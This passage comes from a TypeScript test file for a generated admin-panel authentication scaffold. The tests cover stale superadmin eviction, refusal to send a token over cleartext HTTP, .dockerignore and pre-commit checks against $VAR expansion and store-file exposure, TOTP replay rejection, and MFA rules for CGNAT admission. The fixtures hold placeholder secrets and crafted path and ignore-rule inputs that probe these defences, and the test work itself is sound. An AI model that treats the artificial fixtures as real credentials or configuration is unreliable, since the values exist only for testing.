              process.env.BACKOFFICE_OWNER_ID = 'bo_custom'
              process.env.BACKOFFICE_OWNER_EMAIL = 'stale-env@acme.example'
              process.env.BACKOFFICE_OWNER_PASSWORD_HASH =
                'scrypt$16384$8$1$staleenv000000000000000000000000$' + 'a'.repeat(128)
              const customEnvEvictMod = (await import(`${pathToFileURL(tempSessionTs).href}?customEnvSuperadminEvict=1`)) as {
                ensureStaffStateHydrated: () => Promise<void>
                getStaffAccountByEmail: (email: string) => { id: string } | null
                verifyStaffPassword: (pw: string, acc?: { passwordHash: string } | null) => boolean
              }
              await customEnvEvictMod.ensureStaffStateHydrated()
              const staleCustomOwner = customEnvEvictMod.getStaffAccountByEmail('stale-env@acme.example')
              assert.equal(
                staleCustomOwner,
                null,
                'custom-ID env-seeded superadmin must be evicted when Redis holds the authoritative owner'
              )
              assert.equal(
                customEnvEvictMod.verifyStaffPassword('StaleEnvPass!1234', staleCustomOwner ?? undefined),
                false,
                'stale env-seeded superadmin credentials must not authenticate after Redis hydration'
              )
              process.env.BACKOFFICE_OWNER_EMAIL = 'owner@acme.example'
              process.env.BACKOFFICE_OWNER_PASSWORD_HASH = seedOwner.passwordHash
              delete process.env.BACKOFFICE_OWNER_ID

              // Invited superadmin in Redis must NOT evict env-backed bootstrap owner before owner is persisted to Redis
              const prevFetchForInvite = globalThis.fetch
              globalThis.fetch = (async () =>
                new Response(
                  JSON.stringify([
                    {
                      result: [
                        'bo_a1b2c3d4-e',
                        JSON.stringify({
                          ...seedOwner,
                          id: 'bo_a1b2c3d4-e',
                          email: 'invited-superadmin@acme.example',
                          role: 'superadmin',
                          totpEnabled: false,
                        }),
                      ],
                    },
                    { result: [] },
                    { result: [] },
                    { result: [] },
                    { result: null },
                    { result: [] },
                  ]),
                  { status: 200, headers: { 'content-type': 'application/json' } }
                )) as typeof fetch
              try {
                const invitedOnlyMod = (await import(`${pathToFileURL(tempSessionTs).href}?invitedSuperadminKeepsOwner=1`)) as {
                  ensureStaffStateHydrated: () => Promise<void>
                  getStaffAccountByEmail: (email: string) => { id: string } | null
                }
                await invitedOnlyMod.ensureStaffStateHydrated()
                assert.equal(
                  invitedOnlyMod.getStaffAccountByEmail('owner@acme.example')?.id,
                  'bo_owner_01',
                  'invited superadmin UUID in Redis must not evict env-backed bootstrap owner'
                )
                assert.equal(
                  invitedOnlyMod.getStaffAccountByEmail('invited-superadmin@acme.example')?.id,
                  'bo_a1b2c3d4-e'
                )
              } finally {
                globalThis.fetch = prevFetchForInvite
              }

              // In Upstash mode, loadOrInitStaffAccounts ignores a leftover local STAFF_STORE_PATH and uses synchronized BACKOFFICE_OWNER_* env vars
              const leftoverLocalStore = join(sessDir, 'leftover-local-redis-mode.json')
              writeFileSync(
                leftoverLocalStore,
                JSON.stringify({
                  staff: [
                    {
                      ...seedOwner,
                      id: 'bo_owner_99',
                      email: 'owner@acme.example',
                      passwordHash: 'scrypt$16384$8$1$stale$stalehash',
                    },
                  ],
                }),
                'utf8'
              )
              process.env.BACKOFFICE_STAFF_STORE_PATH = leftoverLocalStore
              process.env.BACKOFFICE_OWNER_ID = 'bo_owner_08'
              const redisEnvInitMod = (await import(`${pathToFileURL(tempSessionTs).href}?redisEnvOverLocal=1`)) as {
                getStaffAccountByEmail: (email: string) => { id: string; passwordHash: string } | null
              }
              const redisInitOwner = redisEnvInitMod.getStaffAccountByEmail('owner@acme.example')
              assert.equal(redisInitOwner?.id, 'bo_owner_08', 'Upstash-mode runtime init must ignore leftover local staff store and honor BACKOFFICE_OWNER_ID')
              assert.equal(redisInitOwner?.passwordHash, seedOwner.passwordHash, 'Upstash-mode runtime init must use BACKOFFICE_OWNER_PASSWORD_HASH over leftover local file')

              // CWE-319: Non-loopback HTTP UPSTASH_REDIS_REST_URL must fail closed without sending Bearer token over cleartext HTTP
              let cleartextFetchCalls = 0
              globalThis.fetch = (async () => {
                cleartextFetchCalls += 1
                return new Response('[]', { status: 200 })
              }) as typeof fetch
              process.env.UPSTASH_REDIS_REST_URL = 'http://insecure-redis.acme.example'
              process.env.UPSTASH_REDIS_REST_TOKEN = 'secret-token-never-send-http'
              const insecureHttpMod = (await import(`${pathToFileURL(tempSessionTs).href}?insecureHttp=1`)) as {
                ensureStaffStateHydrated: () => Promise<void>
              }
              await assert.rejects(
                () => insecureHttpMod.ensureStaffStateHydrated(),
                /Unable to read Backoffice staff state from Upstash Redis/
              )
              assert.equal(cleartextFetchCalls, 0, 'non-loopback HTTP UPSTASH_REDIS_REST_URL must never issue fetch or leak Bearer token')
            } finally {
              globalThis.fetch = prevFetch
              process.env.BACKOFFICE_STAFF_STORE_PATH = customStorePath
              if (prevUpstashUrl === undefined) delete process.env.UPSTASH_REDIS_REST_URL
              else process.env.UPSTASH_REDIS_REST_URL = prevUpstashUrl
              if (prevUpstashToken === undefined) delete process.env.UPSTASH_REDIS_REST_TOKEN
              else process.env.UPSTASH_REDIS_REST_TOKEN = prevUpstashToken
              if (prevOwnerIdEnv === undefined) delete process.env.BACKOFFICE_OWNER_ID
              else process.env.BACKOFFICE_OWNER_ID = prevOwnerIdEnv
            }

            // 14d. BACKOFFICE_OWNER_ID rejects session-separator collisions ('__' or trailing '_') while honoring valid IDs
            delete process.env.UPSTASH_REDIS_REST_URL
            delete process.env.UPSTASH_REDIS_REST_TOKEN
            process.env.BACKOFFICE_STAFF_STORE_PATH = join(sessDir, 'nonexistent-owner-id-check.json')
            process.env.BACKOFFICE_OWNER_EMAIL = 'owner@acme.example'
            process.env.BACKOFFICE_OWNER_PASSWORD_HASH = seedOwner.passwordHash
            try {
              for (const badId of ['bo_team__owner', 'bo_team_']) {
                process.env.BACKOFFICE_OWNER_ID = badId
                const badIdMod = (await import(`${pathToFileURL(tempSessionTs).href}?badOwnerId=${encodeURIComponent(badId)}`)) as {
                  getStaffAccountByEmail: (email: string) => { id: string } | null
                  createStaffSessionId: (staffId: string) => string
                  setBackofficeSessionCookie: (res: { cookies: { set: (n: string, v: string, o: { maxAge: number }) => void } }, sid: string) => void
                }
                const acc = badIdMod.getStaffAccountByEmail('owner@acme.example')
                assert.equal(acc?.id, 'bo_owner_01', `malformed BACKOFFICE_OWNER_ID=${badId} must fall back to bo_owner_01`)
                let cookieMaxAge = -1
                const sid = badIdMod.createStaffSessionId(acc!.id)
                badIdMod.setBackofficeSessionCookie(
                  { cookies: { set: (_n, _v, opts) => { cookieMaxAge = opts.maxAge } } },
                  sid
                )
                assert.ok(cookieMaxAge > 86_400, 'fallback owner ID must mint a 7-day session cookie')
              }
              process.env.BACKOFFICE_OWNER_ID = 'bo_owner_02'
              const goodIdMod = (await import(`${pathToFileURL(tempSessionTs).href}?goodOwnerId=1`)) as {
                getStaffAccountByEmail: (email: string) => { id: string } | null
                authorizeStaffPhoneFactorMutation: (params: {
                  account: Record<string, unknown>
                  totpCode?: string
                  currentPassword?: string
                }) => Promise<{ ok: boolean; status?: number }>
                isStaffMfaAccountLocked: (staffId: string) => Promise<boolean>
              }
              assert.equal(goodIdMod.getStaffAccountByEmail('owner@acme.example')?.id, 'bo_owner_02')

              // 14e. Successful authorizeStaffPhoneFactorMutation releases MFA attempt reservations (6+ consecutive valid calls never lock)
              for (let i = 0; i < 6; i += 1) {
                const totpAuth = await goodIdMod.authorizeStaffPhoneFactorMutation({
                  account: { ...seedOwner, id: 'bo_owner_02', totpEnabled: true },
                  totpCode: '123456',
                })
                assert.equal(totpAuth.ok, true, `valid TOTP step-up #${i + 1} must succeed`)
                const pwAuth = await goodIdMod.authorizeStaffPhoneFactorMutation({
                  account: { ...seedOwner, id: 'bo_owner_02', totpEnabled: false },
                  currentPassword: 'ValidPassword!123',
                })
                assert.equal(pwAuth.ok, true, `valid password step-up #${i + 1} must succeed`)
              }
              assert.equal(
                await goodIdMod.isStaffMfaAccountLocked('bo_owner_02'),
                false,
                'valid phone-factor step-up authorizations must release reservations and never lock the account'
              )
              // Replaying the exact same accepted TOTP time-step ('654321') must be rejected (RFC 6238 CWE-294)
              const replayStepUp = await goodIdMod.authorizeStaffPhoneFactorMutation({
                account: { ...seedOwner, id: 'bo_owner_02', totpEnabled: true },
                totpCode: '654321',
              })
              assert.equal(replayStepUp.ok, false, 'replayed TOTP step must be rejected in phone-factor step-up')
              assert.match(sessionServerSrc, /local function setMonotonicCutoff\(revKey, id, rawCutoff\)/)
              assert.match(sessionServerSrc, /setMonotonicCutoff\(revokedBeforeKey, staffId, cutoffMs\)/)
              assert.doesNotMatch(sessionServerSrc, /redis\.call\('HSET', revokedBeforeKey, staffId, cutoffMs\)/)
            } finally {
              process.env.BACKOFFICE_STAFF_STORE_PATH = customStorePath
              if (prevUpstashUrl === undefined) delete process.env.UPSTASH_REDIS_REST_URL
              else process.env.UPSTASH_REDIS_REST_URL = prevUpstashUrl
              if (prevUpstashToken === undefined) delete process.env.UPSTASH_REDIS_REST_TOKEN
              else process.env.UPSTASH_REDIS_REST_TOKEN = prevUpstashToken
              if (prevOwnerIdEnv === undefined) delete process.env.BACKOFFICE_OWNER_ID
              else process.env.BACKOFFICE_OWNER_ID = prevOwnerIdEnv
            }
          } finally {
            process.chdir(prevCwdForCrash)
          }

          // 15. Literal resolved paths in buildBackendDockerignoreContent(backofficeStaffStorePaths) must not truncate on space + '#' and handle Windows directory-case differences fail-closed (CWE-200)
          const literalDockerignore = buildBackendDockerignoreContent({
            backofficeStaffStorePaths: ['/repo/package.json #staff'],
            contextRoot: '/repo',
          })
          assert.match(literalDockerignore, /^package\.json #staff$/m)
          assert.match(literalDockerignore, /^package\.json #staff\.\*$/m)
          assert.doesNotMatch(literalDockerignore, /^package\.json$/m)
          const winCaseDockerignore = buildBackendDockerignoreContent({
            backofficeStaffStorePaths: ['c:\\work\\app\\state\\staff.json'],
            contextRoot: 'C:\\Work\\App',
          })
          assert.match(winCaseDockerignore, /^state\/staff\.json$/m)
          assert.match(winCaseDockerignore, /^state\/staff\.json\.\*$/m)
          assert.throws(
            () =>
              buildBackendDockerignoreContent({
                backofficeStaffStorePaths: ['c:\\work\\app'],
                contextRoot: 'C:\\Work\\App',
              }),
            /must not resolve to the Docker build context root/
          )

          // 16. Bootstrap script auto-creates nested BACKOFFICE_STAFF_STORE_PATH parent directory before acquiring lock
          const nestedBootDir = mkdtempSync(join(tmpdir(), 'eggy-core-nested-boot-'))
          try {
            mkdirSync(join(nestedBootDir, 'scripts'), { recursive: true })
            const nestedBootScript = join(nestedBootDir, 'scripts', 'bootstrap-backoffice-owner.mjs')
            writeFileSync(
              nestedBootScript,
              boScaffoldMod.buildBackofficeOwnerBootstrapScriptMjs({
                brandName: 'Acme',
                backofficeOrigin: 'https://backoffice.acme.example',
              }),
              'utf8'
            )
            writeFileSync(
              join(nestedBootDir, '.dockerignore'),
              buildBackendDockerignoreContent({
                backofficeStaffStorePath: 'nested/sub/staff.json',
              }),
              'utf8'
            )
            execFileSync(process.execPath, [nestedBootScript, '--email', 'nested@acme.example'], {
              cwd: nestedBootDir,
              stdio: 'pipe',
              env: {
                ...process.env,
                BACKOFFICE_STAFF_STORE_PATH: 'nested/sub/staff.json',
                UPSTASH_REDIS_REST_URL: '',
                UPSTASH_REDIS_REST_TOKEN: '',
              },
            })
            assert.equal(existsSync(join(nestedBootDir, 'nested', 'sub', 'staff.json')), true)
          } finally {
            rmSync(nestedBootDir, { recursive: true, force: true })
          }

          // 17. Unescaped $VAR interpolation in .env BACKOFFICE_STAFF_STORE_PATH is rejected across verify-security.mjs, Node & POSIX sh pre-commit hooks, and .dockerignore, while escaped \$ stays literal $
          assert.throws(
            () => buildBackendDockerignoreContent({ backofficeStaffStorePath: '$STORE_DIR/staff.json' }),
            /must not contain unescaped '\$' variable expansion/
          )
          const escapedDollarDockerignore = buildBackendDockerignoreContent({
            backofficeStaffStorePath: 'data/\\$staff.json',
          })
          assert.match(escapedDollarDockerignore, /^data\/\$staff\.json$/m)
          assert.match(escapedDollarDockerignore, /^data\/\$staff\.json\.\*$/m)
          const dollarRepoDir = mkdtempSync(join(tmpdir(), 'eggy-core-dollar-env-'))
          try {
            execFileSync('git', ['init', '-b', 'feat/test-dollar'], { cwd: dollarRepoDir, stdio: 'pipe' })
            mkdirSync(join(dollarRepoDir, 'scripts'), { recursive: true })
            mkdirSync(join(dollarRepoDir, 'data'), { recursive: true })
            writeFileSync(join(dollarRepoDir, 'scripts', 'verify-security.mjs'), buildVerifySecurityScriptMjs('acme-app'), 'utf8')
            const dollarHook = join(dollarRepoDir, 'pre-commit')
            writeFileSync(dollarHook, buildPreCommitHookContent(['main', 'dev', 'hotfix', 'release']), { mode: 0o755 })
            writeFileSync(join(dollarRepoDir, 'README.md'), '# ok\n', 'utf8')
            writeFileSync(join(dollarRepoDir, '.env'), 'STORE_DIR=data\nBACKOFFICE_STAFF_STORE_PATH=$STORE_DIR/staff.json\n', 'utf8')
            execFileSync('git', ['add', 'README.md'], { cwd: dollarRepoDir, stdio: 'pipe' })
            assert.throws(() => {
              execFileSync(process.execPath, [join(dollarRepoDir, 'scripts', 'verify-security.mjs')], {
                cwd: dollarRepoDir,
                stdio: 'pipe',
              })
            }, /must not contain unescaped '\$' variable expansion/)
            assert.throws(() => {
              execFileSync(dollarHook, [], {
                cwd: dollarRepoDir,
                stdio: 'pipe',
                env: { ...process.env, EGGY_VERIFIERS_ALREADY_RAN: '1' },
              })
            }, /contains unescaped \$ variable expansion/)
            if (process.platform !== 'win32') {
              assert.throws(() => {
                execFileSync(dollarHook, [], {
                  cwd: dollarRepoDir,
                  stdio: 'pipe',
                  env: { PATH: noNodePath, HOME: process.env.HOME || dollarRepoDir, EGGY_VERIFIERS_ALREADY_RAN: '1' },
                })
              }, /contains unescaped '\$' variable expansion/)
            }
            // Escaped \$ remains literal $ and blocks staging data/$staff.json under BOTH Node and POSIX sh
            writeFileSync(join(dollarRepoDir, '.env'), 'BACKOFFICE_STAFF_STORE_PATH=data/\\$staff.json\n', 'utf8')
            writeFileSync(join(dollarRepoDir, 'data', '$staff.json'), '{"staff":[]}\n', 'utf8')
            writeFileSync(join(dollarRepoDir, '.dockerignore'), escapedDollarDockerignore, 'utf8')
            execFileSync(process.execPath, [join(dollarRepoDir, 'scripts', 'verify-security.mjs')], {
              cwd: dollarRepoDir,
              stdio: 'pipe',
            })
            // Dockerfile.dockerignore takes precedence over .dockerignore; omitting store exclusion in Dockerfile.dockerignore MUST fail closed
            writeFileSync(join(dollarRepoDir, 'Dockerfile'), 'FROM node:24-alpine\nCOPY . .\n', 'utf8')
            writeFileSync(join(dollarRepoDir, 'Dockerfile.dockerignore'), '.git\nnode_modules\n', 'utf8')
            assert.throws(() => {
              execFileSync(process.execPath, [join(dollarRepoDir, 'scripts', 'verify-security.mjs')], {
                cwd: dollarRepoDir,
                stdio: 'pipe',
              })
            }, /Dockerfile\.dockerignore: must exclude configured BACKOFFICE_STAFF_STORE_PATH/)
            writeFileSync(join(dollarRepoDir, 'Dockerfile.dockerignore'), escapedDollarDockerignore, 'utf8')
            execFileSync(process.execPath, [join(dollarRepoDir, 'scripts', 'verify-security.mjs')], {
              cwd: dollarRepoDir,
              stdio: 'pipe',
            })
            // Directory exclusion (data/ or data/** + trailing unrelated !README.md) must cover data/$staff.json and all sidecars, while data/$staff.json/** and !data/$staff.json.mfa.json fail closed (CWE-200)
            for (const dirRule of ['data/\n!README.md\n', 'data/**\n!README.md\n']) {
              writeFileSync(join(dollarRepoDir, 'Dockerfile.dockerignore'), dirRule, 'utf8')
              execFileSync(process.execPath, [join(dollarRepoDir, 'scripts', 'verify-security.mjs')], {
                cwd: dollarRepoDir,
                stdio: 'pipe',
              })
            }
            for (const badDirRule of ['data/$staff.json/**\n', 'data/\n!data/$staff.json.mfa.json\n']) {
              writeFileSync(join(dollarRepoDir, 'Dockerfile.dockerignore'), badDirRule, 'utf8')
              assert.throws(() => {
                execFileSync(process.execPath, [join(dollarRepoDir, 'scripts', 'verify-security.mjs')], {
                  cwd: dollarRepoDir,
                  stdio: 'pipe',
                })
              }, /Dockerfile\.dockerignore: must exclude configured BACKOFFICE_STAFF_STORE_PATH/)
            }
            // Unrelated trailing '!' exceptions (!README.md, !.env.example) must be accepted, while matching exceptions must fail closed
            writeFileSync(
              join(dollarRepoDir, 'Dockerfile.dockerignore'),
              `${escapedDollarDockerignore}\n!README.md\n!.env.example\n`,
              'utf8'
            )
            execFileSync(process.execPath, [join(dollarRepoDir, 'scripts', 'verify-security.mjs')], {
              cwd: dollarRepoDir,
              stdio: 'pipe',
            })
            for (const badNeg of ['!data/$staff.json', '!data/$staff.json.mfa.json', '!data', '!**$staff.json']) {
              writeFileSync(
                join(dollarRepoDir, 'Dockerfile.dockerignore'),
                `${escapedDollarDockerignore}\n${badNeg}\n`,
                'utf8'
              )
              assert.throws(() => {
                execFileSync(process.execPath, [join(dollarRepoDir, 'scripts', 'verify-security.mjs')], {
                  cwd: dollarRepoDir,
                  stdio: 'pipe',
                })
              }, /Dockerfile\.dockerignore: must exclude configured BACKOFFICE_STAFF_STORE_PATH/)
            }
            rmSync(join(dollarRepoDir, 'Dockerfile.dockerignore'), { force: true })
            rmSync(join(dollarRepoDir, 'Dockerfile'), { force: true })
            execFileSync('git', ['add', '-f', 'data/$staff.json'], { cwd: dollarRepoDir, stdio: 'pipe' })
            assert.throws(() => {
              execFileSync(dollarHook, [], {
                cwd: dollarRepoDir,
                stdio: 'pipe',
                env: { ...process.env, EGGY_VERIFIERS_ALREADY_RAN: '1' },
              })
            }, /refusing to commit configured BACKOFFICE_STAFF_STORE_PATH/)
            if (process.platform !== 'win32') {
              assert.throws(() => {
                execFileSync(dollarHook, [], {
                  cwd: dollarRepoDir,
                  stdio: 'pipe',
                  env: { PATH: noNodePath, HOME: process.env.HOME || dollarRepoDir, EGGY_VERIFIERS_ALREADY_RAN: '1' },
                })
              }, /refusing to commit configured BACKOFFICE_STAFF_STORE_PATH/)
              // CWE-180: Literal __EGGY_ESC_DLR__ / __EGGY_BS2__ marker text in filename must survive POSIX no-Node \$ decoding intact
              execFileSync('git', ['reset', '--', 'data/$staff.json'], { cwd: dollarRepoDir, stdio: 'pipe' })
              writeFileSync(
                join(dollarRepoDir, '.env'),
                'BACKOFFICE_STAFF_STORE_PATH=data/__EGGY_ESC_DLR__\\$__EGGY_BS2__staff.json\n',
                'utf8'
              )
              writeFileSync(join(dollarRepoDir, 'data', '__EGGY_ESC_DLR__$__EGGY_BS2__staff.json'), '{"staff":[]}\n', 'utf8')
              execFileSync('git', ['add', '-f', 'data/__EGGY_ESC_DLR__$__EGGY_BS2__staff.json'], {
                cwd: dollarRepoDir,
                stdio: 'pipe',
              })
              assert.throws(() => {
                execFileSync(dollarHook, [], {
                  cwd: dollarRepoDir,
                  stdio: 'pipe',
                  env: { PATH: noNodePath, HOME: process.env.HOME || dollarRepoDir, EGGY_VERIFIERS_ALREADY_RAN: '1' },
                })
              }, /refusing to commit configured BACKOFFICE_STAFF_STORE_PATH/)
            }
          } finally {
            rmSync(dollarRepoDir, { recursive: true, force: true })
          }

          // 18. Generated Backoffice auth routes enforce second factor on coarse CGNAT admission and step-up auth on phone MFA changes
          const authFiles = boScaffoldMod.buildRunnableBackofficeAppFiles({
            brandName: 'Acme',
            repoName: 'acme-app',
            description: 'Acme Backoffice',
            defaultTheme: 'dark',
            backofficeOrigin: 'https://backoffice.acme.example',
            prodOrigin: 'https://acme.example',
            shadcn: createDefaultShadcnConfiguration(),
          })
          const authActionRoute = authFiles.find(([p]) => p === 'apps/backoffice/app/api/auth/[action]/route.ts')?.[1] || ''
          const googleCbRoute = authFiles.find(([p]) => p === 'apps/backoffice/app/api/auth/callback/google/route.ts')?.[1] || ''
          const secTabUi = authFiles.find(([p]) => p === 'apps/backoffice/components/views/security-tab.tsx')?.[1] || ''
          assert.match(authActionRoute, /const isCoarseCgnatAdmission = vpn\.reason === 'tailscale_control_plane_cgnat_asn'/)
          assert.match(authActionRoute, /function resolveWebAuthnPublicUrl\(request: Request\): URL/)
          assert.match(authActionRoute, /Coarse Tailscale CGNAT network admission requires an enrolled second factor/)
          assert.match(authActionRoute, /authorizeStaffPhoneFactorMutation/)
          assert.match(authActionRoute, /getServerBackofficeViewer\(\{ vpnReason: vpn\.reason \}\)/)
          assert.ok(
            (authActionRoute.match(/vpn\.reason !== 'tailscale_control_plane_cgnat_asn'/g) || []).length >= 3,
            'phone-otp, forgot, and enroll-phone-send must suppress dev credential previews on coarse CGNAT admission'
          )
          assert.match(googleCbRoute, /cgnat_mfa_enrollment_required/)
          assert.match(secTabUi, /id="staff-phone-stepup"/)

          // 18a. CWE-863: Pending password-only phone enrollment challenge is invalidated once TOTP is enabled or verified phone changes
          const factorBindStorePath = join(sessDir, 'phone-factor-bind.json')
          const factorBindOwner = {
            ...seedOwner,
            id: 'bo_owner_01',
            totpEnabled: false,
            phoneE164: '',
            verifiedPhoneChannels: [],
            passkeys: [],
          }
          writeFileSync(factorBindStorePath, JSON.stringify({ staff: [factorBindOwner] }, null, 2), 'utf8')
          const prevAuthSecretForFactorBind = process.env.AUTH_SECRET
          process.env.AUTH_SECRET = '0123456789abcdef0123456789abcdef'
          process.env.BACKOFFICE_STAFF_STORE_PATH = factorBindStorePath
          delete process.env.UPSTASH_REDIS_REST_URL
          delete process.env.UPSTASH_REDIS_REST_TOKEN
          try {
            const factorBindMod = (await import(`${pathToFileURL(tempSessionTs).href}?phoneFactorBind=1`)) as {
              getStaffAccountByEmail: (email: string) => Record<string, unknown> | null
              setBackofficePhoneEnrollCookie: (
                res: { cookies: { set: (n: string, v: string) => void } },
                account: Record<string, unknown>,
                phoneE164: string,
                channel: 'whatsapp',
                code: string
              ) => void
              confirmBackofficePhoneEnrollment: (
                rawCookie: string | undefined,
                staffId: string,
                code: string
              ) => Promise<{ status: string }>
            }
            const preTotpAcc = factorBindMod.getStaffAccountByEmail('owner@acme.example')!
            let capturedEnrollCookie = ''
            factorBindMod.setBackofficePhoneEnrollCookie(
              { cookies: { set: (_n, v) => { capturedEnrollCookie = v } } },
              preTotpAcc,
              '+6281111111111',
              'whatsapp',
              '654321'
            )
            // Session B enables TOTP and sets a verified phone before Session A confirms the stale password-only challenge
            writeFileSync(
              factorBindStorePath,
              JSON.stringify(
                {
                  staff: [
                    {
                      ...factorBindOwner,
                      totpEnabled: true,
                      phoneE164: '+6282222222222',
                      verifiedPhoneChannels: ['whatsapp'],
                    },
                  ],
                },
                null,
                2
              ),
              'utf8'
            )
            const factorBindAfterMod = (await import(`${pathToFileURL(tempSessionTs).href}?phoneFactorBindAfter=1`)) as {
              confirmBackofficePhoneEnrollment: (
                rawCookie: string | undefined,
                staffId: string,
                code: string
              ) => Promise<{ status: string }>
              getStaffAccountByEmail: (email: string) => { phoneE164: string } | null
            }
            const staleConfirmRes = await factorBindAfterMod.confirmBackofficePhoneEnrollment(
              capturedEnrollCookie,
              'bo_owner_01',
              '654321'
            )
            assert.equal(
              staleConfirmRes.status,
              'auth_stale',
              'phone enrollment challenge minted before TOTP enablement must fail with auth_stale once TOTP/verified phone changes'
            )
            assert.equal(
              factorBindAfterMod.getStaffAccountByEmail('owner@acme.example')?.phoneE164,
              '+6282222222222',
              'stale challenge must not overwrite newly verified phone number'
            )

            // Concurrent passkey written to .webauthn.json after module hydration MUST be reloaded under lock and reject stale phone enrollment challenge
            writeFileSync(factorBindStorePath, JSON.stringify({ staff: [factorBindOwner] }, null, 2), 'utf8')
            rmSync(`${factorBindStorePath}.webauthn.json`, { force: true })
            const factorBindWaMod = (await import(`${pathToFileURL(tempSessionTs).href}?phoneFactorBindWa=1`)) as {
              getStaffAccountByEmail: (email: string) => Record<string, unknown> | null
              setBackofficePhoneEnrollCookie: (
                res: { cookies: { set: (n: string, v: string) => void } },
                account: Record<string, unknown>,
                phoneE164: string,
                channel: 'whatsapp',
                code: string
              ) => void
              confirmBackofficePhoneEnrollment: (
                rawCookie: string | undefined,
                staffId: string,
                code: string
              ) => Promise<{ status: string }>
            }
            const prePasskeyAcc = factorBindWaMod.getStaffAccountByEmail('owner@acme.example')!
            let capturedWaEnrollCookie = ''
            factorBindWaMod.setBackofficePhoneEnrollCookie(
              { cookies: { set: (_n, v) => { capturedWaEnrollCookie = v } } },
              prePasskeyAcc,
              '+6281111111111',
              'whatsapp',
              '777888'
            )
            // Another process writes a verified passkey to .webauthn.json without reloading factorBindWaMod in memory
            writeFileSync(
              `${factorBindStorePath}.webauthn.json`,
              JSON.stringify(
                {
                  bo_owner_01: [
                    {
                      id: 'cred_disk_wa',
                      credentialId: 'cred_disk_wa',
                      label: 'Concurrent Passkey',
                      publicKeySpkiBase64: 'MFkwEwYHKoZIzj0CAQYIKoZIzj0DAQcDQgAEtest',
                      counter: 0,
                      createdAt: '2026-01-01T00:00:00.000Z',
                    },
                  ],
                },
                null,
                2
              ),
              'utf8'
            )
            const staleWaConfirmRes = await factorBindWaMod.confirmBackofficePhoneEnrollment(
              capturedWaEnrollCookie,
              'bo_owner_01',
              '777888'
            )
            assert.equal(
              staleWaConfirmRes.status,
              'auth_stale',
              'confirmBackofficePhoneEnrollment must reload .webauthn.json under lock and reject stale challenge when a concurrent passkey was registered'
            )

            // Rotating totpSecretHex while totpEnabled remains true MUST invalidate a pending phone enrollment challenge
            rmSync(`${factorBindStorePath}.webauthn.json`, { force: true })
            writeFileSync(
              factorBindStorePath,
              JSON.stringify(
                { staff: [{ ...factorBindOwner, totpEnabled: true, totpSecretHex: '1'.repeat(40) }] },
                null,
                2
              ),
              'utf8'
            )
            const factorBindTotpMod = (await import(`${pathToFileURL(tempSessionTs).href}?phoneFactorBindTotpRot=1`)) as {
              getStaffAccountByEmail: (email: string) => Record<string, unknown> | null
              setBackofficePhoneEnrollCookie: (
                res: { cookies: { set: (n: string, v: string) => void } },
                account: Record<string, unknown>,
                phoneE164: string,
                channel: 'whatsapp',
                code: string
              ) => void
              confirmBackofficePhoneEnrollment: (
                rawCookie: string | undefined,
                staffId: string,
                code: string
              ) => Promise<{ status: string }>
            }
            let capturedTotpRotCookie = ''
            factorBindTotpMod.setBackofficePhoneEnrollCookie(
              { cookies: { set: (_n, v) => { capturedTotpRotCookie = v } } },
              factorBindTotpMod.getStaffAccountByEmail('owner@acme.example')!,
              '+6281111111111',
              'whatsapp',
              '333444'
            )
            writeFileSync(
              factorBindStorePath,
              JSON.stringify(
                { staff: [{ ...factorBindOwner, totpEnabled: true, totpSecretHex: '2'.repeat(40) }] },
                null,
                2
              ),
              'utf8'
            )
            const staleTotpRotRes = await factorBindTotpMod.confirmBackofficePhoneEnrollment(
              capturedTotpRotCookie,
              'bo_owner_01',
              '333444'
            )
            assert.equal(
              staleTotpRotRes.status,
              'auth_stale',
              'rotating totpSecretHex while totpEnabled stays true must invalidate pending phone enrollment challenge'
            )
          } finally {
            if (prevAuthSecretForFactorBind === undefined) delete process.env.AUTH_SECRET
            else process.env.AUTH_SECRET = prevAuthSecretForFactorBind
            process.env.BACKOFFICE_STAFF_STORE_PATH = customStorePath
          }

          // 18b. CWE-308 & CWE-200: Coarse CGNAT requires completed MFA session assurance (mfaVerified) AND totpOtpAuthUri is redacted once TOTP is enabled
          const cgnatSessStorePath = join(sessDir, 'cgnat-session-check.json')
          const cgnatOwnerNoMfa = {
            ...seedOwner,
            id: 'bo_owner_01',
            totpEnabled: false,
            phoneE164: '+6281234567890',
            verifiedPhoneChannels: ['whatsapp'],
            passkeys: [],
          }
          writeFileSync(cgnatSessStorePath, JSON.stringify({ staff: [cgnatOwnerNoMfa] }, null, 2), 'utf8')
          process.env.BACKOFFICE_STAFF_STORE_PATH = cgnatSessStorePath
          delete process.env.UPSTASH_REDIS_REST_URL
          delete process.env.UPSTASH_REDIS_REST_TOKEN
          const cgnatViewerMod = (await import(`${pathToFileURL(tempSessionTs).href}?cgnatSessionCheck=1`)) as {
            createStaffSessionId: (staffId: string, opts?: { mfaVerified?: boolean }) => string
            getServerBackofficeViewer: (opts?: { vpnReason?: string }) => Promise<{
              authenticated: boolean
              authorized: boolean
              user: { totpOtpAuthUri: string } | null
            }>
          }
          const cgnatPwOnlySid = cgnatViewerMod.createStaffSessionId('bo_owner_01')
          process.env.TEST_BO_SESSION_TOKEN = `test_sid:${cgnatPwOnlySid}`
          try {
            const exactViewer = await cgnatViewerMod.getServerBackofficeViewer({
              vpnReason: 'tailscale_control_plane_endpoint',
            })
            assert.equal(exactViewer.authenticated, true, 'exact-IP VPN admission accepts password-only session')
            assert.ok(
              exactViewer.user?.totpOtpAuthUri.startsWith('otpauth://totp/'),
              'unenrolled TOTP viewer exposes otpauth:// provisioning URI'
            )
            const coarsePwOnlyViewer = await cgnatViewerMod.getServerBackofficeViewer({
              vpnReason: 'tailscale_control_plane_cgnat_asn',
            })
            assert.equal(
              coarsePwOnlyViewer.authenticated,
              false,
              'coarse CGNAT admission must reject password-only session even when verified phone MFA is enrolled'
            )
            // With completed MFA assurance (mfaVerified: true) and enrolled factor, coarse CGNAT accepts the session
            const cgnatMfaSid = cgnatViewerMod.createStaffSessionId('bo_owner_01', { mfaVerified: true })
            process.env.TEST_BO_SESSION_TOKEN = `test_sid:${cgnatMfaSid}`
            const coarsePhoneMfaViewer = await cgnatViewerMod.getServerBackofficeViewer({
              vpnReason: 'tailscale_control_plane_cgnat_asn',
            })
            assert.equal(
              coarsePhoneMfaViewer.authenticated,
              true,
              'coarse CGNAT admission accepts MFA-verified session with enrolled factor'
            )
            // With TOTP enabled, totpOtpAuthUri MUST be redacted (CWE-200 / CWE-522) and MFA-verified session accepted on coarse CGNAT
            writeFileSync(
              cgnatSessStorePath,
              JSON.stringify({ staff: [{ ...cgnatOwnerNoMfa, totpEnabled: true }] }, null, 2),
              'utf8'
            )
